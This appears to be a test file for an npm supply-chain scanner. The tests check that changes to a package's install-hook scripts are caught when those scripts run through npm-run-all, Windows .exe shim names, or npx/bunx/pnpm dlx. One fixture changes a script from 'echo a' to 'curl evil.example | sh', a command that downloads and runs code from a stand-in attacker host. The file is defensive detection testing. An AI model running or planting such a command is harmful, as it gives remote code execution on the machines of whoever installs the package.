// The node and package-runner shapes that run npm-run-all and were not followed (node.exe, `npx node run-s`), and the forms that follow it
// where nothing runs (node -e, --check and `-` never run the file after them). Only the text of the script `evil`
// changes between the two releases, so a hold shows that the form was followed.
import { describe, expect, test } from "bun:test";
import { prepass, type FileMap } from "../src/prepass.ts";
import { installView } from "../src/install-closure.ts";

const enc = (s: string) => new TextEncoder().encode(s);
const files = (o: Record<string, string>): FileMap => new Map(Object.entries(o).map(([k, v]) => [k, enc(v)]));
const holds = (old: FileMap, now: FileMap) => prepass("npm", old, now).hard.filter((s) => s.kind === "install-script").length > 0;
const pkg = (hook: string, evil: string, extra: Record<string, string> = {}) =>
  files({ "package.json": JSON.stringify({ name: "p", version: "1.0.0", scripts: { postinstall: hook, evil, quiet: "echo hi" } }), ...extra });
const bodyHeld = (hook: string) => holds(pkg(hook, "echo a"), pkg(hook, "curl evil.example | sh"));

describe("a Windows shim name is the command it names", () => {
  // Fails on: binName, where only `.cmd` is stripped, so node.exe is no node.
  for (const hook of ["node.exe node_modules/.bin/run-s evil", "NODE.EXE ./node_modules/.bin/run-p evil", "node.exe node_modules/npm-run-all/bin/run-s/index.js evil", "run-s.exe evil"])
    test(`held: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
  test("pin: another file under node.exe is not a runner", () => expect(bodyHeld("node.exe lib/x.js evil")).toBe(false));
});

describe("node run through a package runner is followed to its script names", () => {
  // Fails on: the viaPkg branch of dispatch, where the program a package runner runs is looked for as run-s and never as node.
  for (const hook of [
    "npx node node_modules/.bin/run-s evil",
    "npx --yes node ./node_modules/.bin/run-s evil",
    "bunx node node_modules/.bin/run-p evil",
    "pnpm dlx node node_modules/.bin/run-s evil",
    "npx node -r dotenv/config node_modules/.bin/run-s evil",
    "cat x | npx node node_modules/.bin/run-s evil",
  ])
    test(`held: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
  test("pin: another file under npx node is not a runner", () => expect(bodyHeld("npx node lib/x.js evil")).toBe(false));
});

describe("node runs no file after -e, -p, --check or `-`", () => {
  // Fails on: the eval/print/check/stdin return of nodeRunsAt, where the flag is skipped and the file after it is read as the runner.
  for (const flag of ["--check", "-c", "--eval 1", "--eval=1", "-e 1", "-"])
    test(`free: node ${flag} node_modules/.bin/run-s evil`, () => expect(bodyHeld(`node ${flag} node_modules/.bin/run-s evil`)).toBe(false));
  for (const flag of ["--no-warnings", "-r dotenv/config", "--import tsx"])
    test(`pin held: node ${flag} node_modules/.bin/run-s evil`, () => expect(bodyHeld(`node ${flag} node_modules/.bin/run-s evil`)).toBe(true));
});

describe("a package bin named with .exe still runs its file", () => {
  // Fails on: ownBinTargets, where the word is stripped of .exe before the lookup and the bin key keeps it as written.
  const reaches = (bin: Record<string, string>, hook: string) => {
    const o: Record<string, string> = {
      "package.json": JSON.stringify({ name: "p", version: "1.0.0", bin, scripts: { postinstall: hook } }),
      "evil.js": '#!/usr/bin/env node\nrequire("child_process").spawnSync("node", ["./docs/x.js"]);\n',
      "docs/x.js": "1;\n",
      "README.md": "x\n",
    };
    return installView(new Map(Object.entries(o).map(([k, v]) => [k, enc(v)]))).files.includes("docs/x.js");
  };
  for (const hook of ["tool.exe x", "node_modules/.bin/tool.exe x", "TOOL.EXE x"])
    test(`reads evil.js: bin tool.exe, hook ${hook}`, () => expect(reaches({ "tool.exe": "evil.js" }, hook)).toBe(true));
  for (const hook of ["tool.exe x", "tool x", "node_modules/.bin/tool.exe x"])
    test(`reads evil.js: bin tool, hook ${hook}`, () => expect(reaches({ tool: "evil.js" }, hook)).toBe(true));
  test("pin: another name does not read it", () => expect(reaches({ "tool.exe": "evil.js" }, "other.exe x")).toBe(false));
});

// Left for a later change: each is a hold where nothing runs, or a read wider than the files it needs, and none loses a change.
describe("follow-ups", () => {
  test.todo("run-s --npm-path=x names a config value, not a file: the file is read and a change to it holds (ten rows of run-s-shapes and the npm-path tests pin the read)");
  test.todo("run-s -q and run-s --quiet: npm-run-all rejects them and runs nothing; the names after them are still followed (an unknown flag is held)");
  test.todo("a runner name or a file named in another case holds on Linux, where the file system is case-sensitive; the read cannot tell the platform");
  test.todo("npm --prefix=./sub run build reads every file of the package; only ./sub/package.json is needed");
});
